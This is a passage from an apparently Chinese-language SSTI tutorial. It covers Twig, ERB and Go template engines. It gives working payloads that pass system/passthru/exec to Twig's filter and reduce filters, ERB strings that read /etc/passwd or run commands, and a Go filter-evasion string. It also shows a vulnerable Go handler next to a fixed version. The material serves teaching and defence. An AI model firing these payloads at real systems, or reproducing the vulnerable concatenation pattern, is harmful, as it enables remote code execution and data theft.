从源码中可以看到，`$array` 和 `$arrow` 直接被 `array_filter` 函数调用。 `array_filter` 函数可以用回调函数过滤数组中的元素，如果我们自定义一个危险函数，将造成代码执行或命令执行：

```
php > $arr = ["id"];
php > array_filter($arr,"system");
uid=0(root) gid=0(root) groups=0(root)
php >
```

```
poc:
{{["id"]|filter("system")}}
{{["id"]|filter("passthru")}}
{{["id"]|filter("exec")}}    // 无回显
```

**reduce**

这个 `reduce` 过滤器使用箭头函数迭代地将序列或映射中的多个元素缩减为单个值。箭头函数接收上一次迭代的返回值和序列或映射的当前值：

```
{% set numbers = [1, 2, 3] %}
{{ numbers|reduce((carry, v) => carry + v) }}
// Output: 6
```

类似于 `map`，模板编译的过程中会进入 `twig_array_reduce` 函数，这个 `twig_array_reduce` 函数的源码如下：

```
function twig_array_reduce($array, $arrow, $initial = null)
{
    if (!\is_array($array)) {
        $array = iterator_to_array($array);
    }

    return array_reduce($array, $arrow, $initial);    // $array, $arrow 和 $initial 直接被 array_reduce 函数调用
}
```

从源码中可以看到，`$array` 和 `$arrow` 直接被 `array_filter` 函数调用。 `array_reduce` 函数可以发送数组中的值到用户自定义函数，并返回一个字符串。如果我们自定义一个危险函数，将造成代码执行或命令执行。

直接给出 Payload：

```
{{[0, 0]|reduce("system", "id")}}
{{[0, 0]|reduce("passthru", "id")}}
{{[0, 0]|reduce("exec", "id")}}    // 无回显
```

## ERB模板注入

Ruby的SSTI

```ruby
<% 写逻辑脚本(Ruby语法) %>
<%= 直接输出变量值或运算结果 %>
```

遇到的很少，简单的写一下

```
<%= File.read("/etc/passwd")%>
```

验证是否存在ERB模板注入，也可以利用`<%= self.name %>`测试如果弹出相关内容说明存在ERB模板注入

而且大概率可以转到RCE了

```
<%= IO.popen('id').readlines()%>
```

或者是源码中存在的一些函数进行操作

当然由于其是面向对象的，也可以采用类似继承链的方式来找上下文

```ruby
require 'erb'

template = "text to be generated: <%= x %>"
erb_object = ERB.new(template)
x = self.class.name
puts erb_object.result(binding())
=begin
输出text to be generated: Object
=end
```

## Golang模板注入

Go语言本身提供了两种引擎

```
html/template和text/template
```

其中text/template是不会主动转义用户输入的

首先要了解一下Go模板的语法

在Go中，`{{}}`被称为pipeline，我们可以将其视为函数或者某个函数值，`{{.}}`是表示当前作用域的对象

对于Go的模板来说，每个操作都是基于源码上下文本身的。也就是说，你无法在Go的模板注入中做出类似于Python的SSTI中的操作:直接去调用`os subprocess`这些系统库

但是相似的，作为模板他们都具备`if` 这个功能，但是go在这方面更为健全

```
html/template提供了and函数
{{if and A B}}如果全真默认返回最后一个，一旦遇到假的就会返回假值
or函数和其相似
{{if and A B}}如果全假默认返回最后一个，一旦遇到真的就会返回真值
eq：判断相等 (eq a b)

ne：判断不等 (ne a b)

lt：小于 (lt a b)

le：小于等于 (le a b)

gt：大于 (gt a b)

ge：大于等于 (ge a b)
```

除此之外，在Go模板中还有一些内置的函数来帮助执行

```
call 调用函数值 //call .Func "args"
index 按索引/key来取得一个元素 index x i ==x[i] 如果要取当前作用域的元素则使用 index . [key]
slice 截取切片/数组的长度
len 返回长度
```

在模板中可以用调用`template.New('xxx').Funcs(template,FuncMap)`来创建自定义函数

`|`可以和`{{}}`进行搭配，例如`{{.}} | printf "%s\n" "abcd"`

也可以在里面`{{A|B}}`，此时左边的输出作为右边的输入

`{{.}}`的结果将会被传递到printf，且传递参数的位置是abcd之后

### 基本应用

可以用这个来测试是否存在

```
{{println 0B101101011011011110001010110}}//存在则输出95272022
```

像flask的ssti一样，要会打`{{}}`，但是要用if这些语句来辅助的时候不能不知道怎么做

```
条件判断
{{if pipeline}} T1 {{end}}
{{if pipeline}} T1 {{else}} T0 {{end}}
{{if pipeline}} T1 {{else if pipeline}} T0 {{end}}
{{if pipeline}} T1 {{else}}{{if pipeline}} T0 {{end}}{{end}}

range..end迭代
{{range pipeline}} T1 {{end}}
{{range pipeline}} T1 {{else}} T0 {{end}}

with..end设置.的值
{{with pipeline}} T1 {{end}}
{{with pipeline}} T1 {{else}} T0 {{end}}

template 引入模板
{{template 'login'}}

{{with pipeline}} T1 {{end}}
  如果管道值为空，则不产生输出；否则，dot 将被设置为管道值，T1 将被执行。

{{with pipeline}} T1 {{else}} T0 {{end}}
  如果管道值为空，dot不受影响，T0会被执行；否则，dot会被设置为pipeline的值，T1 会被执行。
  with和if的区别在于with会将返回值储存在"."中，后续可以访问。
```

一但知道源码的有哪些对象就能够进行敏感内容的泄露

同时如果有危险函数就会被调用进行一些越权操作

当过滤严格的时候也可以做一些混淆

比如这篇[文章]([Golang中的SSTI | CoolCat' Blog](https://blog.thekingofduck.com/post/ssti-in-golnag/))中的最后

```
{{/*"}}{{"*/}}{{- printf `%sam%s` `who` `i`| .Secret -}}{{/*"}}{{"*/}}
```

直接草拦正则

### 例题

~~砍一刀~~看一道例题，没有源码

到这里可能会有些人很疑惑`.`的作用规则

大概是这样的，在模板中

- 如果 `.` 是 **struct**，写 `.Field` 会取结构体的字段或方法；
- 如果 `.` 是 **map**，写 `.key` 会尝试取 map["key"]；
- 如果 `.` 是 **FuncMap**（本质上也是 map[string]interface{}），写 `.exec` 就是取出 `map["exec"]`。

`.`强调的是当前上下文的对象，而直接引用的则是强调全局

### 防御

你知道的，我们一直没有提到`html/template`

它能够防御住XSS以及并且转义大部分的js代码

但是至于危险函数这些还是要从源头上根治，拒绝我们的直接渲染/拼接

对于渲染的问题，千万不要拼接，采用`{{.[对象]}}`的方法去返回

引用这位[师傅]([Go语言下的模板注入-先知社区](https://xz.aliyun.com/news/12088))的例子

```
package main
import (
    "fmt"
    "net/http"
    "strings"
    "text/template"
)
type User struct {
    Id     int
    Name   string
    Passwd string
}

func StringTplExam(w http.ResponseWriter, r *http.Request) {
    user := &User{1, "admin", "123456"}
    r.ParseForm()
    arg := strings.Join(r.PostForm["name"], "")
    tpl1 := fmt.Sprintf(`<h1>Hi, ` + arg + `</h1> Your name is ` + arg + `!`)//使用Sprintf，将数据进行拼接以后返回纯文本再赋值给tpl1；
    html, err := template.New("login").Parse(tpl1)//进行模板渲染
    //这里创建一个名为 "login" 的模板，并将模板字符串 tpl1 解析到该模板中。template.New()函数作用是创建一个新的模板，Parse()是用于解析模板字符串。
    html = template.Must(html, err)
    html.Execute(w, user)
}

func main() {
    server := http.Server{
        Addr: "127.0.0.1:8080",
    }
    http.HandleFunc("/login", StringTplExam)
    server.ListenAndServe()
}

fix:
func StringTpl2Exam(w http.ResponseWriter, r *http.Request) {
    user := &User{1, "tyskill", "tyskill"}
    r.ParseForm()
    arg := strings.Join(r.PostForm["name"], "")
    tpl := `<h1>Hi, {{ .arg }}</h1><br>Your name is {{ .Name }}`
    data := map[string]string{
        "arg":  arg,
        "Name": user.Name,
    }
    html := template.Must(template.New("login").Parse(tpl))
    html.Execute(w, data)
}
```

防御点解析:

1. 模板中使用 `{{ .arg }}` 和 `{{ .Name }}` 来引用变量。可以防止直接将用户输入的内容作为字符串插入到模板中，模板引擎会对这些变量进行合适的转义。
2. 创建了一个名为 `data` 的 `map`，用于存储模板中需要的数据。在这个 `map` 中，键名与模板中的变量名相对应，键值则为相应的数据。这样可以避免直接将用户输入的值作为变量名，减少了可能的安全风险。
